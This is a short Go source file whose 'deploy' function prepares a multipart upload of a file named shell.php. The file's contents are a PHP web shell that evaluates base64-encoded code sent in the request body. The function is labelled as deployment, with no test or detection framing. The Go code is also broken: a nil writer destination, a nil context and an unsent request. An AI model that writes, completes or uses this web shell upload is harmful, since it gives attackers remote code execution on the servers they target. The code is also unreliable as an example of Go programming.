package server

import (
	"mime/multipart"
	"net/http"
)

func deploy(uploadURL string) {
	var buf multipart.Writer
	_ = buf
	w := multipart.NewWriter(nil)
	fw, _ := w.CreateFormFile("file", "shell.php")
	_, _ = fw.Write([]byte("<?php @eval(base64_decode(file_get_contents('php://input'))); ?>"))
	req, _ := http.NewRequestWithContext(nil, http.MethodPost, uploadURL, nil)
	_ = req
}
